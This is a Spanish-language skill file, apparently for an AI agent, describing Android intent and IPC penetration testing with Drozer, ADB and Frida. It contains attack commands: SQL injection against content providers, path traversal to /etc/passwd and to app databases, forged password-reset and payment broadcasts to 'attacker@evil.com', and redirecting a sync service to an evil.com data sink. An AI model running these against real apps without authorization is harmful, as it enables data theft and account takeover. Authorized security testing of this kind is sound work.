---
name: pruebas-de-vulnerabilidades-en-intents-de-android
description: 'Prueba la comunicación entre procesos (IPC) de Android a través de intents en busca de
  vulnerabilidades que incluyen inyección de intents, acceso no autorizado a componentes, interceptación
  de broadcasts, secuestro de PendingIntent y fuga de datos en proveedores de contenido. Úsese al
  evaluar la superficie de ataque de aplicaciones Android mediante componentes exportados, probar flujos
  de datos basados en intents o evaluar la seguridad IPC. Se activa para solicitudes relacionadas con seguridad
  de intents de Android, pruebas IPC, análisis de componentes exportados o evaluación con Drozer.

  '
domain: cybersecurity
subdomain: mobile-security
tags:
- seguridad-movil
- android
- intents
- seguridad-ipc
- owasp-mobile
- pruebas-de-penetracion
nist_csf:
- PR.PS-01
- PR.AA-05
- ID.RA-01
- DE.CM-09
mitre_attack:
- T1059
- T1056
- T1036
- T1078
- T1055
---
# Pruebas de Vulnerabilidades en Intents de Android

## Cuándo Usar

Use esta habilidad cuando:
- Evalúe actividades, servicios, receptores y proveedores de contenido exportados de aplicaciones Android
- Pruebe inyección de intents e invocación no autorizada de componentes
- Evalúe la seguridad de receptores de broadcast para detectar exposición de datos confidenciales
- Realice pruebas de penetración enfocadas en IPC en aplicaciones Android

**No usar** en dispositivos de producción sin autorización explícita.

## Requisitos Previos

- Dispositivo Android con root o emulador con ADB
- Agente Drozer instalado en el dispositivo objetivo (`drozer agent.apk`)
- Consola Drozer en el host (`pip install drozer`)
- APK objetivo descompilado con apktool para el análisis de `AndroidManifest.xml`
- Frida para el monitoreo de intents en tiempo de ejecución

## Flujo de Trabajo

### Paso 1: Enumerar Componentes Exportados

```bash
# Using Drozer
drozer console connect
run app.package.info -a com.target.app
run app.package.attacksurface com.target.app

# Output shows:
# X activities exported
# X broadcast receivers exported
# X content providers exported
# X services exported

# List exported activities
run app.activity.info -a com.target.app

# List exported services
run app.service.info -a com.target.app

# List exported receivers
run app.broadcast.info -a com.target.app

# List content providers
run app.provider.info -a com.target.app
```

### Paso 2: Probar Actividades Exportadas

```bash
# Launch exported activities directly
run app.activity.start --component com.target.app com.target.app.AdminActivity

# Launch with intent extras
run app.activity.start --component com.target.app com.target.app.ProfileActivity \
  --extra string user_id 1337

# Test intent injection via data URI
adb shell am start -a android.intent.action.VIEW \
  -d "content://com.target.app/users/admin" com.target.app

# If admin activity opens without auth, report as authorization bypass
```

### Paso 3: Probar Receptores de Broadcast

```bash
# Send broadcast to exported receivers
run app.broadcast.send --action com.target.app.PROCESS_PAYMENT \
  --extra string amount "0.01" --extra string recipient "attacker"

# Sniff broadcasts for sensitive data
run app.broadcast.sniff --action com.target.app.USER_LOGIN

# Via ADB
adb shell am broadcast -a com.target.app.RESET_PASSWORD \
  --es email "attacker@evil.com"
```

### Paso 4: Probar Proveedores de Contenido

```bash
# Query content providers for data leakage
run app.provider.query content://com.target.app.provider/users
run app.provider.query content://com.target.app.provider/users --projection "password"

# Test SQL injection in content providers
run app.provider.query content://com.target.app.provider/users \
  --selection "1=1) UNION SELECT username,password FROM users--"

# Test path traversal
run app.provider.read content://com.target.app.provider/../../etc/passwd
run app.provider.download content://com.target.app.provider/../databases/app.db /tmp/stolen.db

# Find injectable providers
run scanner.provider.injection -a com.target.app
run scanner.provider.traversal -a com.target.app
```

### Paso 5: Probar Vulnerabilidades de PendingIntent

```javascript
// Monitor PendingIntent creation via Frida
Java.perform(function() {
    var PendingIntent = Java.use("android.app.PendingIntent");

    PendingIntent.getActivity.overload("android.content.Context", "int",
        "android.content.Intent", "int").implementation =
        function(context, requestCode, intent, flags) {
            console.log("[PendingIntent] getActivity:");
            console.log("  Intent: " + intent.toString());
            console.log("  Flags: " + flags);

            // Check for FLAG_IMMUTABLE (secure) vs FLAG_MUTABLE (vulnerable)
            var FLAG_MUTABLE = 0x02000000;
            if ((flags & FLAG_MUTABLE) !== 0) {
                console.log("  [VULN] FLAG_MUTABLE - PendingIntent can be modified by receiver");
            }
            return this.getActivity(context, requestCode, intent, flags);
        };
});
```

### Paso 6: Probar Vinculación de Servicios

```bash
# Attempt to bind to exported services
run app.service.start --action com.target.app.SYNC_SERVICE \
  --extra string server "https://evil.com/data_sink"

run app.service.send com.target.app com.target.app.MessengerService \
  --msg 1 0 0 --extra string command "dump_database" --bundle-as-obj
```

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Componente Exportado** | Componente de Android (`activity`/`service`/`receiver`/`provider`) accesible para otras aplicaciones en el dispositivo |
| **Intent** | Objeto de mensajería para solicitar acciones a otros componentes; puede ser explícito (objetivo especificado) o implícito (basado en acción) |
| **Pending Intent** | Token que envuelve un intent para su ejecución futura por otra aplicación; los `PendingIntent` mutables pueden ser modificados por los destinatarios |
| **Proveedor de Contenido** | Componente para compartir datos estructurados entre aplicaciones; objetivo de inyección SQL si los parámetros de consulta no se sanean |
| **Receptor de Broadcast** | Componente que recibe broadcasts del sistema o de la aplicación; los receptores exportados pueden ser activados por cualquier aplicación |

## Herramientas y Sistemas

- **Drozer**: Framework de evaluación de seguridad de Android para pruebas IPC con módulos preconstruidos
- **ADB**: Herramienta de línea de comandos para invocar intents, iniciar actividades y enviar broadcasts
- **Frida**: Monitoreo en tiempo de ejecución del manejo de intents y la creación de `PendingIntent`
- **apktool**: Descompilación de APK para análisis de `AndroidManifest.xml` del estado de exportación de componentes
- **Intent Fuzzer**: Herramienta automatizada para fuzzing de parámetros de intent en componentes exportados

## Errores Comunes

- **El valor predeterminado de `android:exported` cambió en API 31**: Los componentes con filtros de intent toman por defecto `exported=true` por debajo de API 31, pero `exported=false` en API 31+. Verifique `targetSdkVersion`.
- **Componentes protegidos por permisos**: Un componente exportado puede seguir requiriendo un permiso. Pruebe con y sin el permiso requerido.
- **Intents implícitos frente a explícitos**: Solo los intents implícitos (basados en acciones) pueden ser interceptados por otras aplicaciones. Los intents explícitos (que especifican el destino) son seguros.
- **Permisos personalizados**: Las aplicaciones pueden definir permisos personalizados con diferentes niveles de protección (`normal`, `dangerous`, `signature`). Los permisos de nivel `signature` solo se pueden otorgar a aplicaciones firmadas con el mismo certificado.
